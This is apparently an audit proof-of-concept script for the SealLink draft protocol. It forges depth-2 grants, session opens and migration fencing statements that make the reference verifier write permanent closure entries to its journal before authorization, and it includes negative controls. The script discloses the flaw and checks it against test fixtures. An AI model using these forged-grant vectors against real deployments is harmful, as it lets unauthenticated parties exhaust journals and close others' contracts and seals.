#!/usr/bin/env python3
"""PoC C1-02 (F-02, BLOCKER, Class I): Unbounded Zero-Pre-Auth FencedJournal &
External CAS Witness Exhaustion in admit_and_reserve, verify_session_open,
and verify_migration(mode="activate").

Proves against unmodified SealLink v1.0.0-draft.24 (58ab5b5af4d1a8c1):
  Vector A1 (admit_and_reserve Step 8 pre-auth contract closure flood):
    Given ONE public non-delegable root_grant (no delegate field; attacker holds
    ZERO issuer/delegate/victim-executor keys), an unauthenticated attacker wraps
    root_grant in a forged depth-2 leaf_grant pointing to attacker-signed
    contracts C_0..C_2 whose seals reference ANY confirmed spent P2WPKH UTXO.
    Step 8 _verify_contract_and_framework(..., journal=journal) durably appends
    3 permanent closure(subject_kind="contract", cause="SEAL_SPENT") entries and
    advances the external CAS witness (pos 0 -> 3) BEFORE Step 9 checks
    "delegate" in root_gp, delegate signature, leaf.contract_id == root.contract_id,
    or leaf.executor == executor_cfg.
  Vector A2 (verify_session_open Step 8 pre-auth contract closure flood):
    Same forged depth-2 leaf_grant targeting verify_session_open with C_3 appends
    a 4th permanent closure and advances external CAS witness pos 3 -> 4.
  Vector A3 (Step 9 GRANT_ROW_STOPPED before delegate signature):
    On a public delegable root_grant with a spent stop coin (attacker holds ZERO
    delegate.key), a forged leaf_grant with an invalid signature triggers Step 9
    closure(subject_kind="row", cause="GRANT_ROW_STOPPED") (pos 4 -> 5) BEFORE
    verifying the child grant's delegate signature.
  Vector B (verify_migration mode="activate" pre-auth seal closure flood):
    An attacker owning ONE cheap Namecoin name d/evil-src calls
    verify_migration(mode="activate", local_executor_pin=victim_dest) with
    fencing_statement set to statement_kind="profile-section" + seal=<ANY
    confirmed spent UTXO> (ZERO holder_assent, ZERO dest_accept_stmt).
    verify_statement(..., journal=journal) runs BEFORE checking statement_kind,
    holder_assent, or dest_accept_stmt, durably writing unbounded
    closure(subject_kind="seal", cause="SEAL_SPENT") entries (pos 0 -> 2).
  Negative Controls:
    NC-A: Depth-1 forged root_grant signature refuses WIRE_SIGNATURE with 0 writes.
    NC-B: verify_migration(mode="stage") with the same malicious bundle performs
          0 journal writes.
"""
import hashlib
import os
import sys

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
sys.path.insert(0, os.path.join(REPO_ROOT, "tools"))

import seallink_ref as sl
import seallink_verifier as sv

NET = "main"
GEN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
BASE_TIME = 1_760_000_000


def _h(label: str) -> str:
    return hashlib.sha256(label.encode()).hexdigest()


def _der_sig_hex() -> str:
    return "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _name_firstupdate_script(name: str, value_str: str, owner_policy: dict) -> str:
    spk, _ = sl.compile_script_policy(owner_policy)
    rand_hex = "00" * 20
    script = (
        bytes([0x52])
        + sl._push_data(name.encode("utf-8"))
        + sl._push_data(bytes.fromhex(rand_hex))
        + sl._push_data(value_str.encode("utf-8"))
        + bytes([0x6D, 0x6D])
        + spk
    )
    return script.hex()


def _make_chain_base(tip_height: int) -> dict:
    tip_hash = _h(f"blk-{tip_height}")
    blocks = {_h(f"blk-{h}"): h for h in range(1, tip_height + 1)}
    block_times = {str(h): BASE_TIME + h * 600 for h in range(1, tip_height + 1)}
    tip_time = block_times[str(tip_height)]
    return {
        "best_header_height": tip_height,
        "block_times": block_times,
        "blocks": blocks,
        "clock_watermark": tip_time,
        "comparison_peers": [
            {"hash_at_tip": tip_hash, "healthy": True, "height": tip_height, "id": "p1"}
        ],
        "genesis": GEN,
        "in_ibd": False,
        "names": {},
        "network": NET,
        "node_reachable": True,
        "now": tip_time,
        "observation_bracket": {
            "consistent": True,
            "end": {"hash": tip_hash, "height": tip_height},
            "start": {"hash": tip_hash, "height": tip_height},
        },
        "tip_first_sight": tip_time,
        "tip_hash": tip_hash,
        "tip_header_time": tip_time,
        "tip_height": tip_height,
        "txindex": True,
        "txs": {},
    }


def _ensure_funding_tx(chain_dict: dict, label: str, cpk: str) -> str:
    ftx = _h(f"fund-{label}")
    if ftx not in chain_dict["txs"]:
        spk, _ = sl.compile_script_policy({"kind": "key", "pk": cpk})
        chain_dict["txs"][ftx] = {
            "block_hash": _h("blk-1"),
            "block_time": chain_dict["block_times"]["1"],
            "confirmed_height": 1,
            "inputs": [],
            "outputs": {"0": {"script_pubkey_hex": spk.hex(), "value_sat": 100000}},
        }
    return ftx


def _add_name(chain_dict: dict, name: str, owner_sk: bytes, value_obj: dict, height: int) -> tuple[dict, str]:
    owner_cpk = sl.compressed_pubkey(owner_sk)
    owner_pol = {"kind": "key", "pk": owner_cpk}
    val_str = sl.jcs_encode(value_obj).decode("utf-8")
    txid = _h(f"reg-{name}-{height}")
    bhash = _h(f"blk-{height}")
    btime = chain_dict["block_times"][str(height)]
    out_spk = _name_firstupdate_script(name, val_str, owner_pol)
    ftx = _ensure_funding_tx(chain_dict, name, owner_cpk)
    chain_dict["txs"][txid] = {
        "block_hash": bhash,
        "block_time": btime,
        "confirmed_height": height,
        "inputs": [{"prev_txid": ftx, "prev_vout": 0, "witness": [_der_sig_hex(), owner_cpk]}],
        "outputs": {"0": {"script_pubkey_hex": out_spk, "value_sat": 10000}},
    }
    chain_dict["names"][name] = {
        "history_available": True,
        "history_truncated": False,
        "last_update_height": height,
        "owner_policy": owner_pol,
        "registration": {"txid": txid, "vout": 0},
        "updates": [
            {
                "block_hash": bhash,
                "confirmed_height": height,
                "firstupdate_self_funded": True,
                "op": "NAME_FIRSTUPDATE",
                "output_script_hex": out_spk,
                "owner_authored": True,
                "owner_policy": owner_pol,
                "prev_owner_sighash_all": True,
                "txid": txid,
                "value": val_str,
                "vout": 0,
            }
        ],
        "value": val_str,
    }
    pin = {
        "name": name,
        "owner_policy": owner_pol,
        "registration": {"txid": txid, "vout": 0},
    }
    return pin, txid


def _add_spent_p2wpkh_utxo(chain_dict: dict, label: str, sk: bytes, cre_h: int, spend_h: int) -> tuple[dict, str, str]:
    cpk = sl.compressed_pubkey(sk)
    pol = {"kind": "key", "pk": cpk}
    spk, _ = sl.compile_script_policy(pol)
    cre_txid = _h(f"cre-{label}")
    sp_txid = _h(f"spend-{label}")
    ftx = _ensure_funding_tx(chain_dict, f"prev-{label}", cpk)
    chain_dict["txs"][cre_txid] = {
        "block_hash": _h(f"blk-{cre_h}"),
        "block_time": chain_dict["block_times"][str(cre_h)],
        "confirmed_height": cre_h,
        "inputs": [{"prev_txid": ftx, "prev_vout": 0, "witness": [_der_sig_hex(), cpk]}],
        "outputs": {"0": {"script_pubkey_hex": spk.hex(), "spent_by_txid": sp_txid, "value_sat": 5000}},
    }
    chain_dict["txs"][sp_txid] = {
        "block_hash": _h(f"blk-{spend_h}"),
        "block_time": chain_dict["block_times"][str(spend_h)],
        "confirmed_height": spend_h,
        "inputs": [{"prev_txid": cre_txid, "prev_vout": 0, "witness": [_der_sig_hex(), cpk]}],
        "outputs": {"0": {"script_pubkey_hex": spk.hex(), "value_sat": 4000}},
    }
    return {"script_policy": pol, "txid": cre_txid, "vout": 0}, cre_txid, sp_txid


def _add_unspent_p2wpkh_utxo(chain_dict: dict, label: str, sk: bytes, cre_h: int) -> tuple[dict, str]:
    cpk = sl.compressed_pubkey(sk)
    pol = {"kind": "key", "pk": cpk}
    spk, _ = sl.compile_script_policy(pol)
    cre_txid = _h(f"cre-{label}")
    ftx = _ensure_funding_tx(chain_dict, f"prev-{label}", cpk)
    chain_dict["txs"][cre_txid] = {
        "block_hash": _h(f"blk-{cre_h}"),
        "block_time": chain_dict["block_times"][str(cre_h)],
        "confirmed_height": cre_h,
        "inputs": [{"prev_txid": ftx, "prev_vout": 0, "witness": [_der_sig_hex(), cpk]}],
        "outputs": {"0": {"script_pubkey_hex": spk.hex(), "value_sat": 5000}},
    }
    return {"script_policy": pol, "txid": cre_txid, "vout": 0}, cre_txid


def _make_attacker_contract_with_spent_seal(
    idx: int,
    chain_dict: dict,
    p1_sk: bytes,
    p2_sk: bytes,
    seal_sk: bytes,
    tip_time: int,
) -> tuple[dict, list[dict], str]:
    p1_pk = sl.xonly_pubkey(p1_sk)
    p2_pk = sl.xonly_pubkey(p2_sk)
    seal_utxo, _, _ = _add_spent_p2wpkh_utxo(chain_dict, f"contract-seal-{idx}", seal_sk, 50, 60)
    clause_salt = _h(f"clause-salt-{idx}")
    clause_obj = {"title": f"Clause {idx}"}
    clause_comm = sl.clause_commit(clause_salt, clause_obj)
    contract = {
        "clause_commitments": [clause_comm],
        "contract_salt": _h(f"csalt-{idx}"),
        "genesis": GEN,
        "network": NET,
        "parties": [
            {"party_id": "p1", "role": "client", "signing_policy": {"m": 1, "pks": [p1_pk]}},
            {"party_id": "p2", "role": "provider", "signing_policy": {"m": 1, "pks": [p2_pk]}},
        ],
        "profile": "mail-v1",
        "seal": seal_utxo,
        "type": "seallink-contract/1",
        "window": {"not_before_height": 10},
    }
    cid = sl.object_id(contract)
    assents = []
    for pid, prole, sk in (("p1", "client", p1_sk), ("p2", "provider", p2_sk)):
        ap = {
            "expires_at": tip_time + 3600,
            "genesis": GEN,
            "issued_at": tip_time - 60,
            "network": NET,
            "nonce": _h(f"assent-nonce-{idx}-{pid}"),
            "party_id": pid,
            "party_role": prole,
            "target_id": cid,
            "target_type": "seallink-contract/1",
            "type": "seallink-assent/1",
        }
        assents.append(sl.sign_envelope(ap, [sk]))
    return contract, assents, cid


def main() -> int:
    assert sv.jsonschema_available(), "jsonschema Draft 2020-12 MUST be installed"
    v = sv.Tier1Verifier(
        NET,
        GEN,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "bearer-sessions", "service-migration"},
    )

    tip_height = 100
    cd = _make_chain_base(tip_height)
    tip_time = cd["now"]

    # Victim executor & ONE public non-delegable root grant from id/public-issuer
    iss_own_sk = sl.deterministic_privkey("c1-02-iss-own")
    iss_grant_sk = sl.deterministic_privkey("c1-02-iss-grant")
    iss_grant_pk = sl.xonly_pubkey(iss_grant_sk)
    iss_grant_pol = {"m": 1, "pks": [iss_grant_pk]}

    exec_own_sk = sl.deterministic_privkey("c1-02-exec-own")
    exec_key_sk = sl.deterministic_privkey("c1-02-exec-key")
    exec_key_pk = sl.xonly_pubkey(exec_key_sk)

    iss_pin, _ = _add_name(
        cd,
        "id/public-issuer",
        iss_own_sk,
        {"link": {"grant": iss_grant_pk}},
        height=20,
    )
    _add_name(
        cd,
        "d/victim-exec",
        exec_own_sk,
        {"link": {"grant": sl.xonly_pubkey(sl.deterministic_privkey("c1-02-vex-g"))}},
        height=21,
    )
    executor_cfg = {
        "actions": ["mail/read"],
        "key": exec_key_pk,
        "name": "d/victim-exec",
    }

    # Public non-delegable root grant (NO delegate field, issued for some unrelated recipient)
    honest_rcpt_sk = sl.deterministic_privkey("c1-02-honest-rcpt")
    honest_rcpt_pk = sl.xonly_pubkey(honest_rcpt_sk)
    root_seal, _ = _add_unspent_p2wpkh_utxo(cd, "root-grant-seal", iss_own_sk, 40)
    root_gp = {
        "capabilities": [{"action": "mail/read", "target": "mailbox:public", "where": {}}],
        "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
        "genesis": GEN,
        "issuer": {
            "name": iss_pin["name"],
            "owner_policy": iss_pin["owner_policy"],
            "registration": iss_pin["registration"],
            "role_policy": iss_grant_pol,
        },
        "network": NET,
        "not_after_height": 200,
        "not_before_height": 10,
        "recent_block": _h("blk-80"),
        "recipient": {"key": honest_rcpt_pk, "mode": "key"},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": root_seal},
        "type": "seallink-grant/1",
    }
    root_grant = sl.sign_envelope(root_gp, [iss_grant_sk])
    root_gid = sl.object_id(root_gp)

    # Attacker's own disposable keys (ZERO victim or issuer keys!)
    atk_sk = sl.deterministic_privkey("c1-02-atk")
    atk_pk = sl.xonly_pubkey(atk_sk)
    atk_p1_sk = sl.deterministic_privkey("c1-02-atk-p1")
    atk_p2_sk = sl.deterministic_privkey("c1-02-atk-p2")
    atk_seal_sk = sl.deterministic_privkey("c1-02-atk-seal")
    leaf_seal, _ = _add_unspent_p2wpkh_utxo(cd, "leaf-seal", atk_sk, 45)

    jid_a = _h("journal-vector-a")
    ext_witness_a = {
        "active_write_token": 1,
        "commitment": sl.journal_commit_init(jid_a, NET, GEN),
        "genesis": GEN,
        "journal_id": jid_a,
        "network": NET,
        "pos": 0,
    }
    j_a = sv.FencedJournal(jid_a, external_witness=ext_witness_a, write_token=1, chain_scope=(NET, GEN))

    # --- VECTOR A1: admit_and_reserve Step 8 unbounded pre-auth contract closure flood ---
    flood_cids = []
    for i in range(3):
        c_obj, assents, cid = _make_attacker_contract_with_spent_seal(i, cd, atk_p1_sk, atk_p2_sk, atk_seal_sk, tip_time)
        flood_cids.append(cid)
        leaf_gp = {
            "capabilities": [{"action": "mail/read", "target": "mailbox:public", "where": {}}],
            "contract_id": cid,
            "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
            "genesis": GEN,
            "network": NET,
            "not_after_height": 200,
            "not_before_height": 10,
            "parent": {"grant_id": root_gid, "ordinal": 1},
            "recent_block": _h("blk-80"),
            "recipient": {"key": atk_pk, "mode": "key"},
            "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": leaf_seal},
            "type": "seallink-grant/1",
        }
        # Forged child grant signed by attacker's random key (root_grant isn't even delegable!)
        leaf_grant = sl.sign_envelope(leaf_gp, [atk_sk])
        leaf_gid = sl.object_id(leaf_gp)
        inv_p = {
            "action": "mail/read",
            "arguments": {"folder": "inbox", "message_id": "msg-1"},
            "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
            "exp": tip_time + 300,
            "genesis": GEN,
            "iat": tip_time - 10,
            "network": NET,
            "nonce": _h(f"inv-nonce-{i}"),
            "proof_path": [{"grant_id": root_gid}, {"grant_id": leaf_gid}],
            "target": "mailbox:public",
            "type": "seallink-invocation/1",
        }
        inv_env = sl.sign_envelope(inv_p, [atk_sk])
        res_i = v.admit_and_reserve(
            inv_env,
            {"contract": c_obj, "contract_assents": assents, "grants": [root_grant, leaf_grant]},
            sv.ChainView(cd),
            j_a,
            executor_cfg,
        )
        assert res_i.verdict == "REFUSE" and res_i.refusal_code == "SEAL_SPENT", f"A1[{i}] got {res_i}"

    assert j_a.pos == 3 and ext_witness_a["pos"] == 3, f"Expected pos=3, got {j_a.pos}/{ext_witness_a['pos']}"
    for cid in flood_cids:
        assert j_a.lookup_closure({"subject_id": cid, "subject_kind": "contract"}) is not None

    # --- VECTOR A2: verify_session_open Step 8 pre-auth contract closure flood ---
    c3, assents3, cid3 = _make_attacker_contract_with_spent_seal(3, cd, atk_p1_sk, atk_p2_sk, atk_seal_sk, tip_time)
    leaf3_gp = {
        "capabilities": [{"action": "mail/read", "target": "mailbox:public", "where": {}}],
        "contract_id": cid3,
        "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
        "genesis": GEN,
        "network": NET,
        "not_after_height": 200,
        "not_before_height": 10,
        "parent": {"grant_id": root_gid, "ordinal": 1},
        "recent_block": _h("blk-80"),
        "recipient": {"key": atk_pk, "mode": "key"},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": leaf_seal},
        "type": "seallink-grant/1",
    }
    leaf3_grant = sl.sign_envelope(leaf3_gp, [atk_sk])
    leaf3_gid = sl.object_id(leaf3_gp)
    so_p = {
        "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
        "exp": tip_time + 600,
        "genesis": GEN,
        "iat": tip_time - 10,
        "network": NET,
        "nonce": _h("so-nonce-3"),
        "op": "open",
        "proof_path": [{"grant_id": root_gid}, {"grant_id": leaf3_gid}],
        "quotas": [],
        "slot_binding": "slot-atk-1",
        "type": "seallink-session-open/1",
    }
    so_env = sl.sign_envelope(so_p, [atk_sk])
    res_so = v.verify_session_open(
        so_env,
        {"contract": c3, "contract_assents": assents3, "grants": [root_grant, leaf3_grant]},
        sv.ChainView(cd),
        j_a,
        executor_cfg,
    )
    assert res_so.verdict == "REFUSE" and res_so.refusal_code == "SEAL_SPENT", f"A2 got {res_so}"
    assert j_a.pos == 4 and ext_witness_a["pos"] == 4
    assert j_a.lookup_closure({"subject_id": cid3, "subject_kind": "contract"}) is not None

    # --- VECTOR A3: Step 9 GRANT_ROW_STOPPED written BEFORE delegate signature check ---
    del_sk = sl.deterministic_privkey("c1-02-honest-delegate")
    del_pk = sl.xonly_pubkey(del_sk)
    del_seal_cpk = sl.compressed_pubkey(sl.deterministic_privkey("c1-02-del-seal"))
    notary_own_sk = sl.deterministic_privkey("c1-02-notary-own")
    notary_pin, _ = _add_name(
        cd,
        "id/notary1",
        notary_own_sk,
        {"link": {"notary": sl.xonly_pubkey(sl.deterministic_privkey("c1-02-notary-role"))}},
        height=22,
    )
    row_utxo, row_cre_txid, row_spend_txid = _add_spent_p2wpkh_utxo(cd, "row-coin-1", del_sk, 40, 82)
    stop_utxo, _, _ = _add_spent_p2wpkh_utxo(cd, "stop-coin-1", iss_own_sk, 40, 85)
    del_root_gp = {
        "capabilities": [{"action": "mail/read", "target": "mailbox:public", "where": {}}],
        "delegate": {
            "child_seal_key": del_seal_cpk,
            "groups": [
                {
                    "ranges": [
                        {
                            "count": 1,
                            "first": 0,
                            "script_policy": row_utxo["script_policy"],
                            "stop_first": 0,
                            "stop_script_policy": stop_utxo["script_policy"],
                            "stop_txid": stop_utxo["txid"],
                            "txid": row_utxo["txid"],
                        }
                    ],
                    "template": {
                        "capabilities": [{"action": "mail/read", "target": "mailbox:public", "where": {}}],
                        "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
                        "notary_mode": "optional_stop",
                        "notary_name": "id/notary1",
                        "recipient_rule": {"key": honest_rcpt_pk, "mode": "exact_key"},
                    },
                }
            ],
            "key": del_pk,
            "notaries": [notary_pin],
            "pools": [],
        },
        "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
        "genesis": GEN,
        "issuer": {
            "name": iss_pin["name"],
            "owner_policy": iss_pin["owner_policy"],
            "registration": iss_pin["registration"],
            "role_policy": iss_grant_pol,
        },
        "network": NET,
        "not_after_height": 200,
        "not_before_height": 10,
        "recent_block": _h("blk-80"),
        "recipient": {"key": honest_rcpt_pk, "mode": "key"},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": root_seal},
        "type": "seallink-grant/1",
    }
    del_root_grant = sl.sign_envelope(del_root_gp, [iss_grant_sk])
    del_root_gid = sl.object_id(del_root_gp)
    forged_child_gp = {
        "capabilities": [{"action": "mail/read", "target": "mailbox:public", "where": {}}],
        "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
        "genesis": GEN,
        "network": NET,
        "not_after_height": 200,
        "not_before_height": 10,
        "parent": {"grant_id": del_root_gid, "ordinal": 1},
        "recent_block": _h("blk-80"),
        "recipient": {"key": atk_pk, "mode": "key"},
        "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": leaf_seal},
        "type": "seallink-grant/1",
    }
    # Signed by attacker key atk_sk (NOT del_sk!) — should fail delegate sig, but Step 9 writes GRANT_ROW_STOPPED first!
    forged_child_grant = sl.sign_envelope(forged_child_gp, [atk_sk])
    forged_child_gid = sl.object_id(forged_child_gp)
    inv_stop_p = {
        "action": "mail/read",
        "arguments": {"folder": "inbox", "message_id": "msg-1"},
        "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
        "exp": tip_time + 300,
        "genesis": GEN,
        "iat": tip_time - 10,
        "network": NET,
        "nonce": _h("inv-nonce-stop"),
        "proof_path": [{"grant_id": del_root_gid}, {"grant_id": forged_child_gid, "issuance_txid": row_spend_txid}],
        "target": "mailbox:public",
        "type": "seallink-invocation/1",
    }
    inv_stop_env = sl.sign_envelope(inv_stop_p, [atk_sk])
    res_stop = v.admit_and_reserve(
        inv_stop_env,
        {"grants": [del_root_grant, forged_child_grant]},
        sv.ChainView(cd),
        j_a,
        executor_cfg,
    )
    assert res_stop.verdict == "REFUSE" and res_stop.refusal_code == "GRANT_ROW_STOPPED", f"A3 got {res_stop}"
    assert j_a.pos == 5 and ext_witness_a["pos"] == 5
    assert j_a.lookup_closure({"grant_id": del_root_gid, "ordinal": 1, "subject_kind": "row"}) is not None

    # --- NEGATIVE CONTROL A: Depth-1 forged root_grant signature writes 0 journal entries ---
    pos_before_nca = j_a.pos
    forged_root = sl.sign_envelope(root_gp, [atk_sk])
    inv_nca = sl.sign_envelope(
        {
            "action": "mail/read",
            "arguments": {"folder": "inbox", "message_id": "msg-1"},
            "executor": {"key": exec_key_pk, "name": "d/victim-exec"},
            "exp": tip_time + 300,
            "genesis": GEN,
            "iat": tip_time - 10,
            "network": NET,
            "nonce": _h("inv-nonce-nca"),
            "proof_path": [{"grant_id": root_gid}],
            "target": "mailbox:public",
            "type": "seallink-invocation/1",
        },
        [honest_rcpt_sk],
    )
    res_nca = v.admit_and_reserve(
        inv_nca,
        {"contract": c3, "contract_assents": assents3, "grants": [forged_root]},
        sv.ChainView(cd),
        j_a,
        executor_cfg,
    )
    assert res_nca.verdict == "REFUSE" and res_nca.refusal_code == "WIRE_SIGNATURE", f"NC-A got {res_nca}"
    assert j_a.pos == pos_before_nca and ext_witness_a["pos"] == pos_before_nca

    # --- VECTOR B: verify_migration(mode="activate") pre-auth seal closure flood ---
    src_own_sk = sl.deterministic_privkey("c1-02-evil-src-own")
    src_rcpt_sk = sl.deterministic_privkey("c1-02-evil-src-rcpt")
    src_rcpt_pk = sl.xonly_pubkey(src_rcpt_sk)
    src_grant_sk = sl.deterministic_privkey("c1-02-evil-src-grant")
    src_grant_pk = sl.xonly_pubkey(src_grant_sk)

    src_manifest = {
        "network": NET,
        "owner": "d/evil-src",
        "seq": 1,
        "service": {
            "actions": ["mail/read"],
            "endpoint": "https://evil-src.example/api",
            "receipt_key": src_rcpt_pk,
            "service_type": "mail",
        },
        "type": "seallink-manifest/1",
    }
    src_man_sha = hashlib.sha256(sl.jcs_encode(src_manifest)).hexdigest()
    src_pin, _ = _add_name(
        cd,
        "d/evil-src",
        src_own_sk,
        {
            "link": {"grant": src_grant_pk},
            "m": {"h": src_man_sha, "s": 1},
        },
        height=25,
    )
    dest_pin = {
        "name": "d/victim-exec",
        "owner_policy": cd["names"]["d/victim-exec"]["updates"][0]["owner_policy"],
        "registration": {"txid": cd["names"]["d/victim-exec"]["updates"][0]["txid"], "vout": 0},
    }
    holder_pin = iss_pin  # arbitrary valid holder name; attacker has ZERO holder keys!

    jid_b = _h("journal-vector-b")
    ext_witness_b = {
        "active_write_token": 1,
        "commitment": sl.journal_commit_init(jid_b, NET, GEN),
        "genesis": GEN,
        "journal_id": jid_b,
        "network": NET,
        "pos": 0,
    }
    j_b = sv.FencedJournal(jid_b, external_witness=ext_witness_b, write_token=1, chain_scope=(NET, GEN))

    spent_seals_b = []
    for k in range(2):
        seal_b, _, _ = _add_spent_p2wpkh_utxo(cd, f"mig-flood-seal-{k}", atk_seal_sk, 50, 62)
        spent_seals_b.append(seal_b)
        mid_k = _h(f"mig-id-{k}")
        inv_mig = {
            "holder_name": holder_pin["name"],
            "items": [],
            "label": "primary",
            "migration_id": mid_k,
            "service_type": "mail",
        }
        inv_mig_sha = hashlib.sha256(sl.jcs_encode(inv_mig)).hexdigest()
        mig_p = {
            "dest_executor": dest_pin,
            "genesis": GEN,
            "holder": holder_pin,
            "inventory_sha256": inv_mig_sha,
            "issued_at": tip_time - 30,
            "journal_commitment": _h(f"src-jcomm-{k}"),
            "journal_pos": k + 1,
            "label": "primary",
            "migration_id": mid_k,
            "network": NET,
            "outstanding_exposure": [],
            "service_type": "mail",
            "source_executor": src_pin,
            "type": "seallink-migration/1",
        }
        mig_env = sl.sign_envelope(mig_p, [src_rcpt_sk])
        # Malicious fencing_statement: statement_kind="profile-section" with spent RevocableSeal!
        fake_fence_p = {
            "body_sha256": _h(f"fake-body-{k}"),
            "genesis": GEN,
            "issuer": src_pin,
            "network": NET,
            "not_after": tip_time + 3600,
            "not_before": tip_time - 60,
            "seal": seal_b,
            "seq": k + 1,
            "statement_kind": "profile-section",
            "subject": {"section_kind": "evil.example/flood"},
            "type": "seallink-statement/1",
        }
        fake_fence = sl.sign_envelope(fake_fence_p, [src_rcpt_sk])
        export_bundle = {
            "fencing_statement": fake_fence,
            "inventory": inv_mig,
            "source_journal_commitment": mig_p["journal_commitment"],
            "source_journal_pos": mig_p["journal_pos"],
        }
        res_mig = v.verify_migration(
            mig_env,
            export_bundle,
            j_b,
            chain=sv.ChainView(cd),
            presented_manifests={"d/evil-src": src_manifest},
            holder_assent=None,
            dest_accept_stmt=None,
            mode="activate",
            local_executor_pin=dest_pin,
        )
        assert res_mig.verdict == "REFUSE" and res_mig.refusal_code == "SERVICE_MIGRATION_INVALID", (
            f"Vector B[{k}] got {res_mig}"
        )

    assert j_b.pos == 2 and ext_witness_b["pos"] == 2, f"Expected Vector B pos=2, got {j_b.pos}"
    for s_b in spent_seals_b:
        assert j_b.lookup_closure({"outpoint": {"txid": s_b["txid"], "vout": s_b["vout"]}, "subject_kind": "seal"}) is not None

    # --- NEGATIVE CONTROL B: mode="stage" performs 0 journal writes ---
    pos_before_ncb = j_b.pos
    seal_ncb, _, _ = _add_spent_p2wpkh_utxo(cd, "mig-ncb-seal", atk_seal_sk, 50, 62)
    fake_fence_ncb = sl.sign_envelope(
        {
            "body_sha256": _h("fake-body-ncb"),
            "genesis": GEN,
            "issuer": src_pin,
            "network": NET,
            "not_after": tip_time + 3600,
            "not_before": tip_time - 60,
            "seal": seal_ncb,
            "seq": 99,
            "statement_kind": "profile-section",
            "subject": {"section_kind": "evil.example/flood"},
            "type": "seallink-statement/1",
        },
        [src_rcpt_sk],
    )
    res_ncb = v.verify_migration(
        mig_env,
        {
            "fencing_statement": fake_fence_ncb,
            "inventory": inv_mig,
            "source_journal_commitment": mig_p["journal_commitment"],
            "source_journal_pos": mig_p["journal_pos"],
        },
        j_b,
        chain=sv.ChainView(cd),
        presented_manifests={"d/evil-src": src_manifest},
        mode="stage",
        local_executor_pin=dest_pin,
    )
    assert res_ncb.verdict == "ADMIT" and j_b.pos == pos_before_ncb and ext_witness_b["pos"] == pos_before_ncb

    print("[PASS] poc_c1_02_preauth_journal_exhaustion:")
    print(f"  Vector A1 (admit_and_reserve forged depth-2 Step 8 flood):  3 contract closures written (CAS pos 0 -> 3)")
    print(f"  Vector A2 (verify_session_open forged depth-2 Step 8):      +1 contract closure written (CAS pos 3 -> 4)")
    print(f"  Vector A3 (Step 9 GRANT_ROW_STOPPED pre-delegate-sig):      +1 row closure written (CAS pos 4 -> 5)")
    print(f"  Vector B  (verify_migration activate profile-section seal): 2 seal closures written (CAS pos 0 -> 2)")
    print(f"  Negative Control A (depth-1 forged root sig):               {res_nca.verdict} {res_nca.refusal_code}, 0 writes")
    print(f"  Negative Control B (verify_migration mode='stage'):         {res_ncb.verdict}, 0 writes")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
